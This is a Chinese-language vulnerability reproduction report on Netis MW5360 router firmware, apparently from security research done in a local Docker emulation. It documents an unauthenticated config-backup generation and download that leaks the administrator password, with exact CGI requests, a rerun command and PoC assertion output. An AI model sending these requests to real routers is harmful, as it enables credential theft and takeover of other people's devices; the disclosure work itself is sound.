# VULN-mw5360-33-unauth-backup-admin-password —— Netis MW5360 V1.0.1.7563 未授权生成/下载配置备份，泄露管理员口令（复现报告）

## 1. 结论

**复现结果：PASS**

匿名 HTTP 客户端（全程不带 Cookie，`skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"`）可以：

1. `POST /cgi-bin/skk_set.cgi`，表单 `mode_name=skk_set&app=backup&backup_get=1&wl_link=0` → `["SUCCESS"]`；
   这一项在 skk_set 的 dispatch 表里（loop_set 0x4193b4，表项 #61，名字 `backup_get`，
   见 `/var/log/boa.log` 的 `[loop_set,3359] ret=126, MAP[61].name=backup_get`），
   由 `IGD_CGI_FUN_MAP`（0x43a8c0）里 `skk_set.cgi` 的 flags==1 表项走到；出厂默认 MIB 下
   `IGD_GetCgiHandler`（0x407900）对 flags==1 表项也会直接派发（同 VULN-mw5360-11 分析的旁路）。
2. 调用之后设备在 web 根目录写出一份整机配置备份：`/var/web/config.dat`（COMPCS 容器，
   约 9.7 KB，尾部固定为 `MW5360/RUSSIA`）。
3. boa 的 `DocumentRoot` 是 `/web`（`/etc/boa/boa.conf` 第 163 行），而 `/web` 是指向 `/var/web`
   的符号链接；boa 又以 `User root` 运行（同文件第 50 行）。因此这份刚写出的文件马上就能被
   **匿名 `GET /config.dat`** 下载（HTTP 200，9794 字节）。文件本身权限是 `----------`（000），
   但 boa 以 root 读取，权限位不起作用。
4. 下载到的配置备份里，**管理员口令几乎按明文存放**：COMPCS 流只会在字符之间插入少量控制字节
   （本次安装的口令 `PwRV34c12eca` 在 blob 中位于偏移 173，字节为
   `50 77 52 56 33 7f 34 63 31 32 65 63 61`，即 "PwRV3" 后插了一个 0x7f）。该 blob 正是
   `upload_config.cgi` 的恢复输入，会被 `fwd` 还原，所以这个编码是可逆的。

- 证据：`evidence/VULN-mw5360-33-unauth-backup-admin-password.pcap`
- 帧数：84
- sha256：`a0bd83bde98cd717e32d70406624de9ea8d88fa86fff374d88244d2df93b10d2`
- nonce：`RV-34c12ecaa412d2184e508453`（PCAP 原始字节中出现 5 次 = 每个请求的 `X-Repro-Nonce` 头）
- CVSS 3.1：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5 High**
  机密性 High 的依据是管理员口令被未授权披露（拿到口令即可登录管理界面）。本条不声称
  完整性/可用性影响，故不按 I/A 计分。

## 2. 前置条件与边界

- 出厂默认 MIB 状态（镜像刚启动、未做过任何配置），容器只发布 80/tcp。
- 全程不需要 Cookie / session：`skk_get.cgi routerState` 在 PoC 第 1 步确认 `login_flag=0`。
- `skk_set.cgi` 是 flags==1 的表项；它在默认 MIB 下可匿名进入 handler，这一点与
  `VULN-mw5360-11-unauth-passwd-change` 相同（同一条 `IGD_GetCgiHandler` 旁路），
  但本条暴露的是**另一条独立的读路径**：`backup_get` 把整机配置写成 web 根目录下的文件，
  再由 boa 匿名分发。
- PoC 第 3 步（`passwd_set`）是**测试夹具**：为了让「泄露的到底是什么」可验证，PoC 用同一条
  未授权旁路把管理员口令设成带 nonce 的随机串，再在下载到的备份里找它。真实攻击者不需要
  改口令——他直接 `backup_get` + `GET /config.dat` 就能读到设备**当前**的口令。
- 编码边界：COMPCS 流不是逐字明文。实测里有的口令会出现 1 个插入字节（如本次的 0x7f），
  个别情况下末字符也会被改写。PoC 用「最长前缀 + 每字符间最多 2 个间隔字节」的匹配来断言，
  本次匹配到 12/12 个字符。
- `config.dat` 在容器里权限是 000（`---------- 1 nobody root 9794`），但 boa 是 root，
  HTTP 200 正常返回。真实设备上如果 boa 以非 root 运行，这一条可能需要另找路径（未验证）。
- 未验证：设备重启/其它时间点 `config.dat` 是否残留、是否有自动清理；也未测 WAN 侧可达性。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`，digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：`MW5360_V1.0.1.7563.bin`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi.mips` sha256
  `1729df2ee5eed91b803fe03b72051993eb1b7be13e9157e3c1ded5d72c241d84`）
- 容器：`docker run -itdP --name mw5360_boa2_12` + 镜像名，`docker port mw5360_boa2_12 80/tcp`
  → 宿主端口 56448
- 观测：宿主机 `lo0` 抓包（`tcp port 56448`），PoC 只走 127.0.0.1，禁用 HTTP 代理

## 4. 可重跑步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_bk "$IMG"
PORT=$(docker port mw5360_bk 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200 后：
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh \
    poc/vuln-mw5360-33-unauth-backup-admin-password.py \
    --target http://127.0.0.1:$PORT \
    --cve VULN-mw5360-33-unauth-backup-admin-password \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

注意：PoC 会改变容器状态（生成 `/var/web/config.dat`、设置管理员口令），所以「对照」
（`GET /config.dat` 在 backup_get 之前不是 COMPCS blob）要求一个**全新**容器；同 nonce
复跑也要换新容器。本次运行输出末行为 `REPRO_VERIFY: PASS`。

## 5. 判定依据

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-33-unauth-backup-admin-password.pcap`，84 帧
- sha256：`a0bd83bde98cd717e32d70406624de9ea8d88fa86fff374d88244d2df93b10d2`
- nonce：`RV-34c12ecaa412d2184e508453`，在 PCAP 原始字节中出现 5 次
  （5 个请求各带一次 `X-Repro-Nonce` 头）；repro-verify 已按 nonce 做绑定校验
- 会话内没有任何 Cookie：全部请求都是匿名

### 5.2 PoC 断言（本次运行，exit_code=0）

```
[PASS] context: no cookie sent and skk_get.cgi reports login_flag=0
[PASS] control: BEFORE backup_get, anonymous GET /config.dat is not a COMPCS blob (file absent: HTTP 302/404)
       -> HTTP 302 body[:80]=b'<HTML><HEAD></HEAD>\n<BODY>\n<H1>302 Redirect</H1>...'
[PASS] setup: anonymous skk_set.cgi passwd_set returns SUCCESS (unique password fixture)
       -> HTTP 200 resp=b'["SUCCESS"]' pw=PwRV34c12eca
[PASS] trigger: anonymous skk_set.cgi backup_get=1 returns SUCCESS
       -> HTTP 200 resp=b'["SUCCESS"]'
[PASS] leak: anonymous GET /config.dat is 200, COMPCS blob ending with MW5360/RUSSIA
       -> HTTP 200 len=9794 head=b'COMPCS\x00\x06\x00\x00&)' tail=b'...MW5360/RUSSIA'
[PASS] leak: administrator password is in the downloaded backup blob (<=2 interspersed bytes per gap)
       -> matched 12/12 chars of password PwRV34c12eca at offset 173, span=13, gaps=1,
          hex=50 77 52 56 33 7f 34 63 31 32 65 63 61
[PASS] control: anonymous skk_get JSON masks the password ("password":""), so /config.dat is an unmasked second path
```

### 5.3 关键响应字节

- `GET /config.dat`（匿名，backup_get 之后）：HTTP 200，9794 字节，
  开头 `43 4f 4d 50 43 53 00 06`（"COMPCS"），结尾 `... 4d 57 35 33 36 30 2f 52 55 53 53 49 41`
  （"MW5360/RUSSIA"）。
- 口令区（偏移 173 起）：
  `50 77 52 56 33 7f 34 63 31 32 65 63 61` = `PwRV3` + `0x7f` + `4c12eca`，
  拼上插入字节即 `PwRV34c12eca`。
- 同一时刻匿名 `skk_get.cgi` JSON 里 `"password":""`（厂商对 JSON 输出做了掩码），
  所以 `/config.dat` 是第二条、且**不掩码**的凭据暴露路径。
- `/var/log/boa.log`：`[loop_set,3359] ret=126, MAP[61].name=backup_get`。

### 5.4 静态 / 环境依据

- `IGD_CGI_FUN_MAP`（0x43a8c0）：`skk_set.cgi -> skk_set 0x419790`，flags == 1；
  `IGD_GetCgiHandler` 0x407900 在默认 MIB 下也会把 flags==1 表项直接派发（同 VULN-mw5360-11）。
- skk_set 的 dispatch 表在 0x43b2a0（loop_set 0x4193b4，每项 20 字节，字段含 name/pre/after/script），
  #61 名字 `backup_get`。
- 容器内：`/etc/boa/boa.conf` 第 163 行 `DocumentRoot /web`、第 50 行 `User root`；
  `/web -> /var/web`；调用 `backup_get` 后 `/var/web/config.dat` 出现
  （`---------- 1 nobody root 9794`），匿名 HTTP 取回 200。

## 6. 对照表

| 步骤 | 请求（均无 Cookie） | 结果 | 说明 |
|---|---|---|---|
| 上下文 | `GET skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` | `"login_flag":"0"` | 确认未登录 |
| 对照（之前） | `GET /config.dat`（不跟随重定向） | HTTP 302，非 COMPCS | 备份文件还没生成 |
| 夹具 | `POST skk_set.cgi` `passwd_set`，password 为 base64(唯一口令) | `["SUCCESS"]` | 设一个可验证的当前口令 |
| 触发 | `POST skk_set.cgi` `app=backup&backup_get=1` | `["SUCCESS"]` | 生成 `/var/web/config.dat` |
| 泄露 | `GET /config.dat` | HTTP 200，9794 字节，COMPCS..MW5360/RUSSIA | 匿名下载整机配置备份 |
| 泄露 | 同上 | 偏移 173：`50 77 52 56 33 7f 34 63 31 32 65 63 61` | 管理员口令（12/12 字符，1 个间隔字节） |
| 对照（掩码） | `GET skk_get.cgi` JSON | `"password":""` | JSON 路径会掩码；备份文件不掩码 |

## 7. 没测的部分 / 边界

- 只测了本镜像（V1.0.1.7563）与出厂默认 MIB；没测其他版本。
- 没有验证 `config.dat` 在很长的口令/特殊字符时的编码行为（只测了 11/12 字符的字母数字口令）。
- 没测设备重启、多次 backup_get、并发生成时 `config.dat` 的残留/覆盖行为。
- 未在 WAN 侧验证可达性（容器只映射 80/tcp 到宿主机）。
- 没有把 COMPCS 的完整编解码器逆出来（只确认「口令字符可恢复、有少量插入字节」），
  所以不声称能把整份备份逐字段解码。
- PoC 的 `passwd_set` 夹具本身依赖同一条 flags==1 旁路；真实攻击者不需要这一步。

## 8. 参考

- PoC：`poc/vuln-mw5360-33-unauth-backup-admin-password.py`
- 证据：`evidence/VULN-mw5360-33-unauth-backup-admin-password.pcap`
- 相邻条目：`VULN-mw5360-11-unauth-passwd-change`（skk_set 未授权写口令，同一条 flags==1 旁路）、
  `VULN-mw5360-12-empty-password-login`、`VULN-mw5360-13-unauth-config-disclosure`（skk_get JSON，
  口令被掩码；本条是另一条不掩码的文件路径）
